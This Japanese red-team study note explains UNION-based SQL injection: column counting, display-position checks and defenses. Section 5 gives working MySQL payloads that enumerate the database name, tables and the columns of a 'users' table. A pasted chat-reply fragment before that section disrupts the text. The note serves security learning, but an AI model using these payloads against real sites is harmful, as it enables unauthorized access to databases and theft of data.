---
tags: [RedTeam, WebSecurity, SQLInjection]
aliases: [UNION-Based SQLi, UNION SQL Injection]
---
# Union-Based SQL Injection

## 1. 概要

Union-Based SQL Injectionは、SQLの`UNION`演算子を利用して、元のSELECT結果へ別のSELECT結果を結合し、アプリケーションの応答から追加データを観測する手法。

データベースのメタデータを参照できる場合、`information_schema`などを利用して、データベース内のテーブル名・カラム名を順に調査できる。

## 2. 攻撃原理

`UNION`は複数のSELECT結果を縦方向に結合する。

結合するSELECT同士には、原則として同じ列数が必要であり、対応する列のデータ型も互換性が必要となる。

```sql
SELECT name, description FROM products
UNION
SELECT username, email FROM users;
```

上記は概念例。実際の成立可否は列数、型、権限、アプリケーションの表示処理に依存する。

`UNION`は重複行を除去する。重複を許容する`UNION ALL`も利用できる。

## 3. 成立条件

- SQL Injectionが成立している
- 注入位置がSELECT文の構造と整合する
- UNIONを含むクエリが実行される
- 結果セットの一部がHTTP応答等に表示される
- 列数・型の条件を満たす

## 4. 検証手順

### 4.1 元のクエリと応答を確認する

まず入力値を変更せずにリクエストを送信し、通常時の応答を記録する。

確認する項目：

- HTTPステータスコード
- レスポンス本文
- 検索結果の表示位置
- 入力値とレスポンスの対応関係
- SQLエラーの有無

### 4.2 ORDER BYによる列数の特定

`ORDER BY`で指定する列番号は、SELECT結果の列位置を表す。

元のSELECTが3列を返す場合、`ORDER BY 3`は成立するが、`ORDER BY 4`は列番号の範囲外となる。

```sql
ORDER BY 1
ORDER BY 2
ORDER BY 3
ORDER BY 4
```

上記はSQL文の末尾に追加する概念例。

| 観測結果 | 解釈 |
|---|---|
| `ORDER BY 1`が成立 | 少なくとも1列ある |
| `ORDER BY 3`が成立 | 少なくとも3列ある |
| `ORDER BY 4`で列番号エラー | 列数は3列である可能性が高い |
| すべて同じ応答 | エラーが隠されている、または入力が反映されていない可能性 |

列数が確定した場合、その数を以降の`UNION SELECT`に使用する。

**注意：** `ORDER BY`による列数特定は、入力位置やSQL構文によっては利用できない。エラーが出ないことだけで列数を断定しない。

### 4.3 UNION SELECTによる列数の確認

`UNION SELECT`では、元のSELECTと同じ列数を指定する必要がある。

元のSELECTが3列の場合：

```sql
UNION SELECT NULL, NULL, NULL
```

列数が合わない場合、DBMSは通常、列数不一致エラーを返す。

`NULL`は複数のデータ型に適合しやすいため、最初の列数確認に利用できる。

ただし、型変換やアプリケーションの処理によっては、`NULL`だけでは十分な確認にならない場合がある。

### 4.4 表示される列の位置を確認する

`UNION SELECT`の結果がHTTPレスポンスに反映される位置を確認する。

```sql
UNION SELECT 'A', 'B', 'C'
```

元のSELECTが3列であり、結果のすべてが表示される場合、`A`、`B`、`C`がそれぞれどの位置に表示されるかを確認する。

確認する項目：

- 画面に表示される列
- HTMLソース内にのみ表示される列
- 結果セットには含まれるが表示されない列
- NULLや型変換による表示の変化

### 4.5 取得対象の列を特定する

表示位置が判明したら、取得したい値がどの列に表示されるかを確認する。

この段階では、列数・型・表示位置が正しく特定できていることが前提となる。

その通り。指摘のとおり、前回の修正版は「UNION-Based SQL Injectionのまとめノート」として不適切な書き方になっていた。

`SELECT DATABASE()`は単独で実行するSQL文であり、SQLインジェクションのペイロードではない。**実際に注入する文字列として、**`UNION SELECT DATABASE()`**の形で記載するべきだった。**

さらに、`information_schema`の探索についても、単独のSELECT文ではなく、元のSELECTに結合するペイロードとして記載する必要がある。

## **5. information_schemaによるメタデータの探索（修正版）**

以下は、MySQLを対象としたUNION-Based SQL Injectionのペイロード例。

前提として、元のSELECTが3列を返し、1列目が画面に表示されるものとする。

### **5.1 現在のデータベース名を取得する**

```
' UNION SELECT DATABASE(), NULL, NULL -- -
```

- `DATABASE()`：現在のデータベース名を取得する
- `NULL, NULL`：元のSELECTと列数を合わせる
- `-- -`：元のSQL文の残りをコメントアウトする

### **5.2 テーブル名を取得する**

```
' UNION SELECT table_name, NULL, NULL
FROM information_schema.tables
WHERE table_schema = DATABASE() -- -
```

現在のデータベースに存在するテーブル名を取得する。

### **5.3 カラム名を取得する**

```
' UNION SELECT column_name, NULL, NULL
FROM information_schema.columns
WHERE table_schema = DATABASE()
AND table_name = 'users' -- -
```

`users`テーブルのカラム名を取得する。

### **5.4 カラムのデータ型を確認する**

```
' UNION SELECT column_name, data_type, NULL
FROM information_schema.columns
WHERE table_schema = DATABASE()
AND table_name = 'users' -- -
```

`users`テーブルのカラム名とデータ型を取得する。

### **5.5 情報探索の流れ**

```
1. データベース名を取得
   UNION SELECT DATABASE(), NULL, NULL
              |
              v
2. テーブル名を取得
   information_schema.tables
              |
              v
3. カラム名を取得
   information_schema.columns
              |
              v
4. カラムのデータ型を確認
              |
              v
5. 対象カラムを特定
```

## **重要な注意点**

上記のペイロードは、元のSQLが次のような構造である場合を想定している。

```
SELECT id, name, description
FROM products
WHERE category = '入力値'
```

この入力位置に対して、先頭のシングルクォートで文字列を閉じ、`UNION SELECT`で結果を結合する。

ただし、**注入位置によっては先頭のシングルクォートやコメントアウトが不要、あるいは別の構文が必要になる。** また、元のSELECTが3列でなければ、NULLの数も変更する必要がある。

## 6. DBMS・環境による違い

| DBMS | メタデータ参照先 |
|---|---|
| MySQL | `information_schema` |
| PostgreSQL | `information_schema`、`pg_catalog` |
| Microsoft SQL Server | `INFORMATION_SCHEMA`、`sys` |
| Oracle | `ALL_TABLES`、`ALL_TAB_COLUMNS`など |
| SQLite | `sqlite_master`、`PRAGMA` |

DBMSによって、現在のデータベース名の取得方法、文字列連結、コメント構文、型変換、メタデータの参照権限が異なる。

詳細は`02_DBMS/`配下を参照。

## 7. 実行結果の読み方

| 観測結果 | 考えられる原因 |
|---|---|
| 列数不一致エラー | UNIONの列数が元のSELECTと一致しない |
| 型不一致エラー | 対応する列の型が互換でない |
| ORDER BYの列番号エラー | 指定した列番号がSELECT結果の範囲外 |
| エラーなし・表示なし | 結果列が画面に出ない、またはアプリが結果を加工している |
| マーカー文字列が表示 | 対応する列が応答へ反映されている可能性 |
| メタデータ参照エラー | DBMSの違い、権限不足、構文不一致など |

## 8. 検知と防御

- パラメータ化クエリを使用する
- 動的なテーブル名・カラム名は許可リストで制御する
- SQLエラーを外部に露出しない
- 不自然なUNION構文や繰り返しの列数探索を監視する
- DBアカウントの参照権限を必要最小限にする
- アプリケーションが必要とするメタデータ参照権限のみを付与する

## 9. 失敗時の確認

- 注入位置が文字列・数値・括弧内のどこか
- 元のSELECTの列数
- 列ごとのデータ型
- ORDER BYの列番号エラーが識別できるか
- 結果が画面へ出力される設計か
- WAF、ORM、アプリケーションによる変換
- DBMSの種類とメタデータ参照権限
- `information_schema`が利用可能か

## 10. 関連ページ

- [[Error_Based_SQLi|Error-Based SQLi]]
- [[Boolean_Based_SQLi|Boolean-Based SQLi]]
- [[03_RedTeam/05_InitialAccess/2_WebAttacks/SQLi/02_DBMS/MySQL|MySQL]]
- [[03_RedTeam/05_InitialAccess/2_WebAttacks/SQLi/02_DBMS/MSSQL|Microsoft SQL Server]]
- [[03_RedTeam/05_InitialAccess/2_WebAttacks/SQLi/index|SQL Injection]]

## 11. 参考資料

- https://portswigger.net/web-security/sql-injection/union-attacks
- https://owasp.org/www-community/attacks/SQL_Injection